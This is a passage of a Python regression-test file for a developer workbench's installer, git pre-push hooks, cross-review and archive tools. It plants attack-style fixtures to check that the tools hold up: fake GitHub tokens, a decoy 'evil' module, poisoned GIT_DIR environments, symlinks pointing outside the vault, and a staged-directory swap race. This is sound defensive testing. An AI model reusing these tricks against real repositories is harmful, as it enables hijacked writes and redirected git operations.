 pend3.unlink();hm2=tp/'h-m2';em2=_ec(hm2);pm2=hm2/'code/pm2';pm2.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tp,em2,'init','-q','-b','main',str(pm2));_stub(pm2/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');code_m2=f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install,wbconf;orig_aw=wbconf.atomic_write_json\ndef _haw(p,*a,**kw):\n if str(p).endswith('.wb-preserved-hookspath.json'): os._exit(94)\n return orig_aw(p,*a,**kw)\nwbconf.atomic_write_json=_haw;install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False))";assert _run_c(['python3','-c',code_m2],em2).returncode==94;assert _run_t([real_git,'-C',str(pm2),'config','--local','--get','core.hooksPath'],em2).returncode==0;assert not(pm2/'.git/hooks/.wb-preserved-hookspath.json').exists();assert _run_t([str(REPO/'install.sh'),'check'],em2).returncode!=0;assert _run_t([real_git,'-C',str(pm2),'config','--local','--get','core.hooksPath'],em2).returncode!=0;assert not(pm2/'.git/hooks/pre-push').exists()and(pm2/'.git/hooks/push-to-checkout').is_file();hs=tp/'h-sh39';es=_ec(hs);_inst_ok(es);bs=tp/'bs39.git';_init_bare(bs,es);ps=hs/'code/ps39';ps.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tp,es,'init','-q','-b','main',str(ps));_setup_repo_cfg(ps,bs,es);(ps/'a.rs').write_text('pub fn f()->i32{1}\n');_gac(ps,es,'init','.');(ps/'.git/hooks/state.txt').write_text('STALE_V0\n');_stub(ps/'.git/hooks/pre-push','#!/bin/sh\n[ "$(basename "$0")" = "pre-push" ] || exit 13\nd=$(dirname "$0")\necho ATOMIC_V2 > "$d/.st.tmp" && mv "$d/.st.tmp" "$d/state.txt"\nexit 0\n');assert _rc0([_lbin(hs,'wb-git-pre-push'),'install','--repo',str(ps),'--preserve-local-hooks'],es);assert _rc0([real_git,'-C',str(ps),'push','-u','origin','main'],dict(es,REVIEW_SKIP='seed'));assert(ps/'.git/hooks/state.txt').read_text() =='ATOMIC_V2\n';big_glb=b'glTF\x02\x00\x00\x00'+b'\x00'* (3*1024*1024);(ps/'asset.glb').write_bytes(big_glb);(ps/'a.rs').write_text('pub fn f()->i32{2}\n');_gac(ps,es,'glb+rs','asset.glb','a.rs');glb_oid=subprocess.check_output([real_git,'-C',str(ps),'rev-parse','HEAD:asset.glb'],env=es).decode().strip();st_ok6:dict= {};cls_map=cr_mod._classify_textual_blobs_batch(str(ps), [glb_oid], {'PATH':es['PATH'],'GIT_NO_REPLACE_OBJECTS':'1'},_status_out=st_ok6,max_inline_blob_bytes=65536);assert cls_map.get(glb_oid)is False and st_ok6.get('bytes_read',999999) <=65536;st_to:dict= {};to_map=cr_mod._classify_textual_blobs_batch(str(ps), [glb_oid], {'PATH':'','GIT_NO_REPLACE_OBJECTS':'1'},_status_out=st_to);assert st_to.get('complete')is False and glb_oid not in to_map;_rl,_db,_cd,_bo,_to,t_oid=cr_mod.read_diff_detailed(str(ps),'origin/main...HEAD',allow_tree_bind=True);assert len(t_oid) >=40;orca_d=tp/'orca-slow-bin';orca_d.mkdir();opids=tp/'orca-nested.pids';_stub(orca_d/'orca-ide',f'#!/bin/sh\nif [ "$1" = "--help" ]; then echo "orca worktree agent-context"; exit 0; fi\nsleep 30 &\ncp=$!\necho "$$ $cp" > {str(opids)!r}\nsleep 30\n');_run_t([_lbin(hs,'wb-status')],dict(es,PATH=f"{orca_d}:{es['PATH']}",WB_STATUS_BUDGET_MS='95'));assert opids.is_file()
 for op in(int(x)for x in opids.read_text().split()if x.isdigit()):
  _t39.sleep(0.05);alv=True
  try:
   os.kill(op,0)
   if ') Z ' in Path(f'/proc/{op}/stat').read_text():alv=False
  except(ProcessLookupError,FileNotFoundError):alv=False
  assert not alv
 lab5=tp/'lab5';lab5.mkdir();_stub(lab5/'tool.sh','#!/bin/sh\necho hi\n');dst5=hs/'vault/Plans/2026-12-27-lab5';st5=tp/'st5'

 def _strip_stage_exec():
  for sd in Path(st5/'archive-stage').glob('*.wb-stage-*'):
   if(sd/'tool.sh').is_file():os.chmod(sd/'tool.sh',420)
 old_e5=os.environ.copy();os.environ.update({'HOME':str(hs),'VAULT_DIR':str(hs/'vault'),'FACTORIO_WB_STATE':str(st5)})
 try:
  assert arch_mod.main([str(lab5),str(dst5)],_before_publish_hook=_strip_stage_exec) ==2 and(not dst5.exists())
 finally:os.environ.clear();os.environ.update(old_e5)
 t_m1=tp/'tm1';t_m1.mkdir();lm1=t_m1/'strict-lab';lm1.mkdir();_stub(lm1/'go.sh','#!/bin/sh\necho ok\n');env_m1=dict(es,WB_TMP_DIR=str(t_m1),WB_DEEP_LAB_MIN_BYTES='1');arch_m1=hs/'vault/Plans/2026-12-27-strict-lab';assert _rc0([_lbin(hs,'wb-archive-lab'),str(lm1),str(arch_m1)],env_m1);mf_m1=arch_m1/'ARCHIVE_MANIFEST.json';mdoc_m1=json.loads(mf_m1.read_text());mdoc_m1['assets'][0]['executable'] ='yes';mf_m1.write_text(json.dumps(mdoc_m1));assert 'strict-lab' in _run_t([_lbin(hs,'wb-status'),'--deep'],env_m1).stdout;_g(real_git,ps,es,'config','extensions.worktreeConfig','true');w7a=tp/'w7a';ps_oth=tp/'ps-oth7';sh7=tp/'sh7';sh7.mkdir();_stub(sh7/'pre-push','#!/bin/sh\necho ORIG7\n');_g(real_git,ps,es,'worktree','add','-q','-b','b7a',str(w7a),'main');_g(real_git,w7a,es,'config','--worktree','core.hooksPath',str(sh7));assert _rc0([_lbin(hs,'wb-git-pre-push'),'install','--repo',str(w7a)],es);_g(real_git,tp,es,'init','-q','-b','main',str(ps_oth));_g(real_git,ps_oth,es,'config','--local','core.hooksPath',str(sh7));assert _rc0([_lbin(hs,'wb-git-pre-push'),'install','--repo',str(ps_oth)],es);w7a_gd=Path((w7a/'.git').read_text().split('gitdir:',1)[1].strip());ps_oth_parked=tp/'ps-oth7-offline';_sh39.rmtree(w7a);_sh39.rmtree(w7a_gd);os.rename(ps_oth,ps_oth_parked);old_e7=os.environ.copy();os.environ.update({'HOME':str(hs),'FACTORIO_WB_STATE':str(hs/'.local/share/factorio-workbench/state')})
 try:
  raised7=False
  try:
   _wbv39.uninstall_tracked_repo_hooks(cfg={'code_dir':str(hs/'code')})
  except RuntimeError:raised7=True
  assert raised7 and _wbv39._is_active_managed_pre_push(sh7/'pre-push');os.rename(ps_oth_parked,ps_oth);_wbv39.uninstall_tracked_repo_hooks(cfg={'code_dir':str(hs/'code')});assert 'ORIG7' in(sh7/'pre-push').read_text()
 finally:os.environ.clear();os.environ.update(old_e7)

def test_r40_reg(tmp_path:Path):
 e=tmp_path;import shutil as _sh40,sys as _sys,time as _t40
 for t in(str(REPO),str(REPO/'lib')):
  if t not in _sys.path:_sys.path.insert(0,t)
 import install as _inst40,wbverify as _wbv40;_z=_load_script('arch_r40',REPO/'bin'/'wb-archive-lab');u=_load_script('cr_r40',REPO/'bin'/'cross-review');k=_load_script('wbr_r40',REPO/'bin'/'wb-run');wbs_mod=_load_script('wbs_r40',REPO/'bin'/'wb-status');d=REAL_GIT;c=e/'h1-40';b=_ec(c);_inst_ok(b);m=c/'.local/share/factorio-workbench/git-hooks';assert _run_t([d,'config','--file',str(c/'.gitconfig'),'--get','core.hooksPath'],b).stdout.strip() ==str(m)
 for _q in({'WB_SIMULATE_INSTALL_FAIL':'mid'}, {'WB_SIMULATE_CHECK_FAIL':'1'}):assert _run_t([str(REPO/'install.sh'),'--check-after'],dict(b, **_q)).returncode!=0;assert _run_t([d,'config','--file',str(c/'.gitconfig'),'--get','core.hooksPath'],b).stdout.strip() ==str(m);assert _wbv40._is_active_managed_pre_push(m/'pre-push')
 g=_lbin(c,'cross-review');cdx_ran=e/'cdx-ran.log';agy_ran=e/'agy-ran.log';_stub(c/'.local/bin/codex',f'#!/bin/sh\necho 1 >> {str(cdx_ran)!r}\ncat >/dev/null\necho "Verdict: OK"\n');_stub(c/'.local/bin/agy',f'#!/bin/sh\necho 1 >> {str(agy_ran)!r}\ncat >/dev/null\necho \'{{"event":"result","result":{{"status":"SUCCESS","response":"Verdict: OK"}}}}\'\n');tok40='ghp_'+ ('S'*32);n=e/'clean40.md';n.write_text('# Clean\n');v=e/f'doc-{tok40}.md';v.write_text('# Clean body\n');w=e/f'notes-{tok40}.md';w.write_text('Clean notes.\n');assert _run_t([g,'--kind','plan','--goal',f'ship {tok40}','--file',str(n)],b).returncode==3;assert _run_t([g,'--kind','plan','--goal','ship','--file',str(v)],b).returncode==3
 assert _run_t([g,'--kind','plan','--goal','ship','--file',str(n),'--round','2','--notes',str(w)],b).returncode==3;h=e/'b40.git';_init_bare(h,b);a=c/'code/p40';a.parent.mkdir(parents=True,exist_ok=True);_g(d,e,b,'init','-q','-b','main',str(a));_setup_repo_cfg(a,h,b);(a/'a.rs').write_text('pub fn a(){}\n');_gac(a,b,'init','.');_push_seed(a,b,'main');_g(d,a,b,'checkout','-q','-b',f'feat/{tok40}','main');(a/'a.rs').write_text('pub fn a2(){}\n');_gac(a,b,'c2','a.rs');assert _run_t([g,'--kind','code','--goal','ship','--repo',str(a),'--diff',f'main...feat/{tok40}'],b).returncode==3;assert not cdx_ran.exists()and not agy_ran.exists();_g(d,a,b,'checkout','-q','main');l=e/'ext-py-hd40';l.mkdir()
 (l/'hook_helper40.py').write_text('VAL = "TRUSTED"\n');(a/'only_in_repo_evil40.py').write_text('raise RuntimeError("IMPORTED_REPO_CHECKOUT_MODULE")\n');_stub(l/'pre-push','#!/usr/bin/env python3\nimport os, sys, hook_helper40\nassert os.path.basename(sys.argv[0]) == "pre-push"\ntry:\n import only_in_repo_evil40\n sys.exit(44)\nexcept ModuleNotFoundError:\n sys.exit(0)\n');_g(d,a,b,'config','--local','core.hooksPath',str(l));assert _rc0([_lbin(c,'wb-git-pre-push'),'install','--repo',str(a)],b);assert _rc0([d,'-C',str(a),'push','origin','main'],dict(b,REVIEW_SKIP='py-syspath'));_g(d,a,b,'checkout','-q','-b','sec-hist40','main');_g(d,a,b,'config','diff.noprefix','true');(a/'.gitattributes').write_text('secret.txt -diff\n');(a/'secret.txt').write_text(f'token={tok40}\n');_gac(a,b,'add sec','.gitattributes','secret.txt');(a/'secret.txt').write_text('redacted\n');_gac(a,b,'rm sec','secret.txt');assert _run_t([g,'--kind','code','--goal','g','--repo',str(a),'--diff','origin/main...HEAD'],b).returncode==3;assert u._is_test_only_relpath('tests/test_unit.py')is True
 for _l in('test_prod_daemon.py','src/test_engine.rs','tests/build.rs','tests/deploy.sh','tests/helper.py'):assert u._is_test_only_relpath(_l)is False
 _g(d,a,b,'checkout','-q','main');_g(d,a,b,'config','--local','--unset','core.hooksPath');_stub(a/'.git/hooks/pre-push','#!/bin/sh\nexit 0\n');assert _rc0([_lbin(c,'wb-git-pre-push'),'install','--repo',str(a),'--preserve-local-hooks'],b);x=a/'.git/hooks/pre-push.wb-chained';os.chmod(x,0o644);assert _run_t([_lbin(c,'wb-git-pre-push'),'uninstall','--repo',str(a)],b).returncode!=0;assert _run_t([d,'-C',str(a),'config','--local','--get','core.hooksPath'],b).returncode==0;assert _wbv40._is_active_managed_pre_push(a/'.git/hooks/pre-push');os.chmod(x,0o755);assert _rc0([_lbin(c,'wb-git-pre-push'),'uninstall','--repo',str(a)],b);assert _run_t([d,'-C',str(a),'config','--local','--get','core.hooksPath'],b).returncode!=0
 for step_stop in('after_mark_completed','after_wal_unlink'):
  f=e/f'tx-{step_stop}';f.mkdir(parents=True,mode=0o700);(f/'pending.json').write_text(json.dumps({'ts':_t40.time(),'home':str(c.resolve()),'tx_id':'t','rollback_incomplete':True,'snapshot': {'managed': []},'journal': {}}));(f/'journal.jsonl').write_text('{"op":"seed","path":"/tmp/x","sha256":"00"}\n');y=False
  try:_inst40._clear_pending_rollback_unlocked(f,_step_hook=lambda s: (_ for _ in()).throw(RuntimeError(s))if s==step_stop else None)
  except RuntimeError:y=True
  assert y;z=os.environ.get('HOME');os.environ['HOME'] =str(c)
  try:assert _inst40._peek_pending_rollback_unlocked(f)is None
  finally:
   if z is None:os.environ.pop('HOME',None)
   else:os.environ['HOME'] =z
  assert not(f/'journal.jsonl').exists()and not(f/'pending.json').exists()
 assert '.*.wb-stage-*/' in(REPO/'vault-template/.gitignore').read_text()and '.wb-archive-stage/' in(REPO/'vault-template/.gitignore').read_text();o=e/'tm6';o.mkdir();j=o/'unarch-lab';j.mkdir();(j/'doc.md').write_text('# Lab\n');p=c/'vault/Plans/.2026-12-27-unarch-lab.wb-stage-deadbeef';p.mkdir(parents=True);q=b'# Lab\n';_v=__import__('hashlib').sha256(q).hexdigest();(p/'doc.md').write_bytes(q);(p/'ARCHIVE_MANIFEST.json').write_text(json.dumps({'files': ['doc.md'],'assets': [{'path':'doc.md','sha256':_v,'bytes':len(q),'executable':False}]}));aa=_run_t([_lbin(c,'wb-status'),'--deep'],dict(b,WB_TMP_DIR=str(o),WB_DEEP_LAB_MIN_BYTES='1'));assert 'unarch-lab' in aa.stdout;_s='{"event":"selected_adapter","name":"NVIDIA RTX","backend":"Vulkan","device_type":"Cpu","device_type":"DiscreteGpu"}'
 _k='INFO bevy_render::renderer: AdapterInfo { name: "NVIDIA RTX", device_type: DiscreteGpu, driver: "NVIDIA", backend: Vulkan }';_t=k.extract_selected_adapter_records(_s+'\n'+_k);assert k.verify_adapter_records('bevy-vulkan',_t)[0]is False;_u=k.extract_selected_adapter_records('{"event":"selected_adapter","name":broken}\n'+_k);assert k.verify_adapter_records('bevy-vulkan',_u)[0]is False;slow_p=e/'slow6';_stub(slow_p,'#!/bin/sh\nsleep 30\n');ab=_t40.perf_counter();wbs_mod._run_daemon_tasks({i: (lambda:wbs_mod._run_tracked_probe([str(slow_p)],timeout=5.0))for i in range(6)},timeout_s=0.05,max_workers=6);assert(_t40.perf_counter() -ab) <0.25

def test_r41_reg(tmp_path:Path):
 b=tmp_path;import shutil as _sh41,sys as _sys,time as _t41
 for _v in(str(REPO),str(REPO/'lib')):
  if _v not in _sys.path:_sys.path.insert(0,_v)
 import wbverify as _wbv41;_m=_load_script('arch_r41',REPO/'bin'/'wb-archive-lab');_e=_load_script('wbr_r41',REPO/'bin'/'wb-run');_s=_load_script('wbs_r41',REPO/'bin'/'wb-status');h=REAL_GIT;i=b/'ext-shared-skills';(i/'cross-review').mkdir(parents=True);(i/'cross-review/SKILL.md').write_text('EXTERNAL_UNTOUCHED\n');_i= (i/'cross-review/SKILL.md').lstat().st_ino;j=b/'h-sym41';(j/'.agents').mkdir(parents=True);(j/'.agents/skills').symlink_to(i);assert _run_t([str(REPO/'install.sh')],_ec(j)).returncode!=0;assert _run_t([str(REPO/'install.sh'),'--dry-run'],_ec(j)).returncode!=0;assert(i/'cross-review/SKILL.md').read_text() =='EXTERNAL_UNTOUCHED\n' and(i/'cross-review/SKILL.md').lstat().st_ino==_i
 s=b/'h2-41';t=_ec(s);_inst_ok(t);_n=s/'.local/share/factorio-workbench/git-hooks';_sh41.rmtree(_n);assert _run_t([str(REPO/'install.sh')],dict(t,WB_SIMULATE_INSTALL_FAIL='mid')).returncode!=0;assert _run_t([h,'config','--file',str(s/'.gitconfig'),'--get','core.hooksPath'],t).stdout.strip() ==str(_n);_o='INFO bevy_render::renderer: AdapterInfo { name: "NVIDIA RTX", device_type: DiscreteGpu, driver: "NVIDIA", backend: Vulkan }';_t=_e.extract_selected_adapter_records('{"event":"selected_adapter","name":"llvmpipe"\n'+_o);assert _e.verify_adapter_records('bevy-vulkan',_t)[0]is False;c=b/'h4a-41';a=_ec(c);_inst_ok(a);m=c/'code/p4a';_g(h,b,a,'init','-q','-b','main',str(m));assert _rc0([_lbin(c,'wb-git-pre-push'),'uninstall','--repo',str(m),'--global'],a)
 assert _run_t([h,'config','--file',str(c/'.gitconfig'),'--get','core.hooksPath'],a).returncode!=0;assert not(c/'.local/share/factorio-workbench/git-hooks/pre-push').exists();e=b/'h4b-41';g=_ec(e);l=b/'custom-gh4b';l.mkdir();_stub(l/'pre-push','#!/bin/sh\necho CUSTOM_GLOBAL_4B\n');e.mkdir(parents=True,exist_ok=True);_g(h,b,g,'config','--file',str(e/'.gitconfig'),'core.hooksPath',str(l));_inst_ok(g);assert _wbv41._is_active_managed_pre_push(l/'pre-push');n=e/'code/p4b';_g(h,b,g,'init','-q','-b','main',str(n));assert _rc0([_lbin(e,'wb-git-pre-push'),'uninstall','--repo',str(n),'--global'],g);assert 'CUSTOM_GLOBAL_4B' in(l/'pre-push').read_text();assert _run_t([h,'config','--file',str(e/'.gitconfig'),'--get','core.hooksPath'],g).stdout.strip() ==str(l);_inst_ok(a);_stub_cdx_ok(c);b5=b/'b5-41.git';_init_bare(b5,a);f=c/'code/rc5';d=c/'code/rp5'
 for q,u in((f,'pub fn clean(){}\n'), (d,'pub fn poison(){}\n')):_g(h,b,a,'init','-q','-b','main',str(q));_setup_repo_cfg(q,b5,a);(q/'lib.rs').write_text(u);_gac(q,a,'c1','.')
 _push_seed(f,a,'main');(f/'lib.rs').write_text('pub fn clean2(){}\n');_gac(f,a,'c2','lib.rs');tok41='ghp_'+ ('P'*32);(d/'lib.rs').write_text(f'// {tok41}\n');_gac(d,a,'p2','lib.rs');_c=dict(a,GIT_DIR=str(d/'.git'),GIT_WORK_TREE=str(d),GIT_COMMON_DIR=str(d/'.git'),GIT_INDEX_FILE=str(d/'.git/index'));assert _rc0([_lbin(c,'cross-review'),'--reviewer','codex','--kind','code','--goal','g','--repo',str(f),'--diff','origin/main...HEAD'],_c);assert _rc0([h,'-C',str(f),'push','origin','main'],a);v=b/'h6-41';e6=_ec(v);sc_bin=b/'sc-bin41';sc_bin.mkdir();sc_state=b/'sc-st41';sc_state.mkdir()
 _stub(sc_bin/'systemctl',f"#!/usr/bin/env python3\nimport os, sys, pathlib\nst = pathlib.Path({str(sc_state)!r})\nargs = [a for a in sys.argv[1:] if a != '--user']\ncmd = args[0] if args else ''\nunits = args[1:]\nif os.environ.get('FAIL_SC_ROLLBACK') == '1' and cmd in ('disable', 'stop'): sys.exit(1)\nif cmd in ('is-enabled', 'is-active'): sys.exit(0 if (st / f'{{units[0]}}.{{cmd}}').exists() else 1)\nif cmd == 'enable':\n for u in units:\n  (st / f'{{u}}.is-enabled').write_text('1')\n  if '--now' in units or '--now' in sys.argv: (st / f'{{u}}.is-active').write_text('1')\nif cmd == 'disable':\n for u in units: (st / f'{{u}}.is-enabled').unlink(missing_ok=True)\nif cmd == 'start':\n for u in units: (st / f'{{u}}.is-active').write_text('1')\nif cmd == 'stop':\n for u in units: (st / f'{{u}}.is-active').unlink(missing_ok=True)\nsys.exit(0)\n")
 w=dict(e6,PATH=f"{sc_bin}:{e6['PATH']}",WB_SIMULATE_CHECK_FAIL='1',FAIL_SC_ROLLBACK='1');assert _run_t([str(REPO/'install.sh'),'--systemd','--check-after'],w).returncode!=0;x=v/'.cache/factorio-workbench/install-tx/pending.json';assert x.is_file()and json.loads(x.read_text()).get('rollback_incomplete')is True;_q=dict(e6,PATH=f"{sc_bin}:{e6['PATH']}");assert _run_t([str(REPO/'install.sh'),'check'],_q).returncode!=0;assert not x.exists()and not(v/'.local/share/factorio-workbench/manifest.json').exists();o=b/'v7-41';(o/'Plans').mkdir(parents=True);(o/'.wb-archive-stage').mkdir(mode=0o700);_l=b/'hijacked-outside41.txt';(o/'.wb-archive-stage/.gitignore').symlink_to(_l);y=b/'st7-sym';z=b/'st7-real';z.mkdir();y.symlink_to(z);(j/'.cache').symlink_to(z);s7=b/'s7-lab';s7.mkdir();(s7/'ok.md').write_text('# ok\n');_u= {k:os.environ.get(k)for k in('HOME','VAULT_DIR','FACTORIO_WB_STATE','TMPDIR')};os.environ.update({'HOME':str(j),'VAULT_DIR':str(o),'FACTORIO_WB_STATE':str(y),'TMPDIR':str(y)})
 try:_z=_m.main([str(s7),str(o/'Plans/2026-12-27-s7')])
 finally:
  for k7,_w in _u.items():
   if _w is None:os.environ.pop(k7,None)
   else:os.environ[k7] =_w
 assert _z==2 and not _l.exists();pid_f8=b/'bg8.pid';_r=b/'spawn-bg8.sh';_stub(_r,f'#!/bin/sh\npython3 -c "import time; time.sleep(30)" </dev/null >/dev/null 2>&1 &\necho $! > {str(pid_f8)!r}\necho ok\n');aa,_x,_=_s._run_tracked_probe([str(_r)],timeout=2.0);assert aa==0 and _x.strip() =='ok';_t41.sleep(0.05);bg_pid8=int(pid_f8.read_text().strip());_k=False
 try:
  os.kill(bg_pid8,0);p=Path(f'/proc/{bg_pid8}/stat')
  if p.exists()and ') Z ' not in p.read_text(encoding='utf-8',errors='replace'):_k=True
 except ProcessLookupError:_k=False
 assert not _k

def test_r42_reg(tmp_path:Path):
 tp=tmp_path;import shutil as _sh42,sys as _sys
 for sp42 in(str(REPO),str(REPO/'lib')):
  if sp42 not in _sys.path:_sys.path.insert(0,sp42)
 import install as _inst42,wbclean as _wbc42,wbverify as _wbv42;cr_mod=_load_script('cr_r42',REPO/'bin'/'cross-review');wbrun_mod=_load_script('wbr_r42',REPO/'bin'/'wb-run');real_git=REAL_GIT;ext_gh=tp/'ext-gh42';ext_gh.mkdir();_stub(ext_gh/'pre-push','#!/bin/sh\necho EXT_HOOK_42\n');ino_gh=(ext_gh/'pre-push').lstat().st_ino;h1=tp/'h1-42';(h1/'.local/share/factorio-workbench').mkdir(parents=True);(h1/'.local/share/factorio-workbench/git-hooks').symlink_to(ext_gh);assert _run_t([str(REPO/'install.sh')],_ec(h1)).returncode!=0;assert(ext_gh/'pre-push').lstat().st_ino==ino_gh and 'EXT_HOOK_42' in(ext_gh/'pre-push').read_text();h2=tp/'h2-42';e2=_ec(h2);h2.mkdir(parents=True,exist_ok=True);gcfg2=h2/'.gitconfig';gcfg2.write_text('[user]\n\tname = T\n')
 def _lock_gcfg_on_check():
  gcfg2.write_text(gcfg2.read_text()+'\t# concurrent user comment\n');(h2/'.gitconfig.lock').write_text('locked\n')
 saved_e2={k:os.environ.get(k)for k in('HOME','XDG_CONFIG_HOME','XDG_DATA_HOME','CODEX_HOME','GEMINI_CLI_HOME','FACTORIO_WB_STATE','WB_SIMULATE_CHECK_FAIL')}
 for k2 in('HOME','XDG_CONFIG_HOME','XDG_DATA_HOME','CODEX_HOME','GEMINI_CLI_HOME'):
  if k2 in e2:os.environ[k2]=e2[k2]
 os.environ['FACTORIO_WB_STATE']=str(h2/'.local/share/factorio-workbench/state');os.environ['WB_SIMULATE_CHECK_FAIL']='1';orig_chk42=_inst42.cmd_check
 def _wrapped_chk(a,quiet_fast=False):_lock_gcfg_on_check();return orig_chk42(a,quiet_fast=quiet_fast)
 _inst42.cmd_check=_wrapped_chk
 try:import argparse as _ap42;rc2=_inst42.run_install_with_rollback(_ap42.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=True,tx_id='',read_only=False))
 finally:
  _inst42.cmd_check=orig_chk42
  for k2,v2 in saved_e2.items():
   if v2 is None:os.environ.pop(k2,None)
   else:os.environ[k2]=v2
 pend2=h2/'.cache/factorio-workbench/install-tx/pending.json';mg_gh2=h2/'.local/share/factorio-workbench/git-hooks';assert rc2!=0 and pend2.is_file()and _wbv42._is_active_managed_pre_push(mg_gh2/'pre-push');(h2/'.gitconfig.lock').unlink();assert _run_t([str(REPO/'install.sh'),'check'],e2).returncode!=0;assert not pend2.exists()and _run_t([real_git,'config','--file',str(gcfg2),'--get','core.hooksPath'],e2).returncode!=0 and 'concurrent user comment' in gcfg2.read_text();h3=tp/'h3-42';e3=_ec(h3);sc3=tp/'sc3-42';sc3.mkdir();st3=tp/'st3-42';st3.mkdir();udir3=h3/'.config/systemd/user'
 _stub(sc3/'systemctl',f"#!/usr/bin/env python3\nimport pathlib,sys\nst=pathlib.Path({str(st3)!r});ud=pathlib.Path({str(udir3)!r})\nargs=[a for a in sys.argv[1:]if a not in('--user','--now')]\ncmd=args[0]if args else '';units=args[1:]\nif cmd in('enable','disable','start','stop'):\n for u in units:\n  if not(ud/u).is_file():sys.exit(1)\nif cmd in('is-enabled','is-active'):sys.exit(0 if(st/f'{{units[0]}}.{{cmd}}').exists()else 1)\nif cmd=='enable':\n for u in units:\n  (st/f'{{u}}.is-enabled').write_text('1')\n  if '--now' in sys.argv:(st/f'{{u}}.is-active').write_text('1')\nif cmd=='disable':\n for u in units:(st/f'{{u}}.is-enabled').unlink(missing_ok=True)\nif cmd=='start':\n for u in units:(st/f'{{u}}.is-active').write_text('1')\nif cmd=='stop':\n for u in units:(st/f'{{u}}.is-active').unlink(missing_ok=True)\nsys.exit(0)\n");e3s=dict(e3,PATH=f"{sc3}:{e3['PATH']}",WB_SIMULATE_CHECK_FAIL='1');assert _run_t([str(REPO/'install.sh'),'--systemd','--check-after'],e3s).returncode!=0;assert not(h3/'.cache/factorio-workbench/install-tx/pending.json').exists()and not list(st3.iterdir());h4=tp/'h4-42';e4=_ec(h4);_inst_ok(e4);ra4=h4/'code/ra4';rb4=h4/'code/rb4';ch4=tp/'ch4';ch4.mkdir()
 for rx in(ra4,rb4):_g(real_git,tp,e4,'init','-q','-b','main',str(rx));_g(real_git,rx,e4,'config','user.email','t@e.com');_g(real_git,rx,e4,'config','user.name','T')
 (ra4/'ok.txt').write_text('ok\n');(ra4/'SHA256SUMS').write_text(__import__('hashlib').sha256(b'ok\n').hexdigest()+'  ok.txt\n');_gac(ra4,e4,'a','.');(rb4/'SHA256SUMS').write_text(('f'*64)+'  missing.bin\n');_gac(rb4,e4,'b','.');_g(real_git,rb4,e4,'config','--local','core.hooksPath',str(ch4));e4_poison=dict(e4,GIT_DIR=str(rb4/'.git'),GIT_WORK_TREE=str(rb4),GIT_COMMON_DIR=str(rb4/'.git'));assert _rc0([_lbin(h4,'wb-verify'),'--repo',str(ra4)],e4_poison);_g(real_git,ra4,e4,'worktree','add','-q','-b','wt-a4',str(tp/'wta4'),'main');_g(real_git,rb4,e4,'checkout','-q','-b','precious-rb4');(rb4/'x').write_text('1');_gac(rb4,e4,'x','x');_g(real_git,rb4,e4,'checkout','-q','main');_g(real_git,rb4,e4,'checkout','-q','precious-rb4');assert _rc0([_lbin(h4,'wb-rm-worktree'),f"path:{tp/'wta4'}",'--delete-branch','--force'],e4_poison)
 assert _run_t([real_git,'-C',str(rb4),'rev-parse','--verify','precious-rb4'],e4).returncode==0;mixed_j='{"event":"selected_adapter","name":"NVIDIA RTX","device_type":"DiscreteGpu","backend":"Vulkan","selected_adapter":{"name":"llvmpipe","device_type":"Cpu","backend":"Vulkan"}}';assert wbrun_mod.verify_adapter_records('bevy-vulkan',wbrun_mod.extract_selected_adapter_records(mixed_j))[0]is False;h7=tp/'h7-42';(h7/'.cargo').mkdir(parents=True);ccfg7=h7/'.cargo/config.toml';ccfg7.write_text('[net]\nretry = 2\n');called_cb7=[];_wbc42.upsert_cargo_config(h7,dry=False,on_before_mutate=lambda d,t:called_cb7.append((d.read_text(),t.read_text())));assert len(called_cb7)==1 and '[profile.dev]' not in called_cb7[0][0]and '[profile.dev]' in called_cb7[0][1];fifo8=tp/'fifo42';os.mkfifo(fifo8);assert _run_t([_lbin(h4,'cross-review'),'--kind','doc','--goal','g','--file',str(fifo8),'--dry-run'],e4).returncode==2


def test_fast_r43_archive_exchange_both_sides(tmp_path):
 tp=tmp_path;arch_mod=_load_script('arch_r43',REPO/'bin'/'wb-archive-lab');v=tp/'vault';(v/'Plans').mkdir(parents=True);s=tp/'s43';s.mkdir();(s/'ok.txt').write_text('NEW\n');d=v/'Plans/d43';d.mkdir();(d/'old.txt').write_text('PRECIOUS_OLD\n');rogue=tp/'rogue43';rogue.mkdir();(rogue/'evil.txt').write_text('UNSCANNED\n');st_d=tp/'st43'
 def _swap_stage_at_exch():
  sr=st_d/'archive-stage';stgs=[p for p in sr.iterdir()if '.wb-stage-' in p.name];assert len(stgs)==1;os.rename(stgs[0],tp/'parked43');os.rename(rogue,stgs[0])
 old_e={k:os.environ.get(k)for k in('HOME','VAULT_DIR','FACTORIO_WB_STATE')};os.environ.update({'HOME':str(tp),'VAULT_DIR':str(v),'FACTORIO_WB_STATE':str(st_d)})
 try:rc=arch_mod.main([str(s),str(d),'--overwrite'],_before_exchange_hook=_swap_stage_at_exch)
 finally:
  for k,val in old_e.items():
   if val is None:os.environ.pop(k,None)
   else:os.environ[k]=val
 assert rc==2 and any((p.read_text()=='PRECIOUS_OLD\n' for p in tp.rglob('old.txt')))

def test_fast_r43_install_strict_snapshot_and_systemd_bus(tmp_path):
 import sys as _sys
 for b in(str(REPO),str(REPO/'lib')):
  if b not in _sys.path:_sys.path.insert(0,b)
 import install as _inst;c=False
 try:_inst._decode_snap_json({'kind':'corrupt_unknown_kind'})
 except ValueError:c=True
 assert c;a=tmp_path/'keep_user_file.txt';a.write_text('KEEP\n');f={'managed':[(a,{'kind':'bogus_kind'})],'absent_seed_files':[],'absent_dirs':[],'systemd_timers':{}};d=False
 try:_inst.restore_managed_inventory(f)
 except ValueError:d=True
 assert d and a.read_text()=='KEEP\n';e=tmp_path/'h-bus43';eb=_ec(e);sc_b=tmp_path/'sc-bus43';sc_b.mkdir();_stub(sc_b/'systemctl','#!/bin/sh\necho "Failed to connect to bus: No medium found" >&2\nexit 1\n');assert _run_t([str(REPO/'install.sh'),'--systemd'],dict(eb,PATH=f"{sc_b}:{eb['PATH']}")).returncode!=0;assert not(e/'.cache/factorio-workbench/install-tx/pending.json').exists()

def test_fast_r43_python_hook_main_module_pickling_and_wt_enum(tmp_path):
 c=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
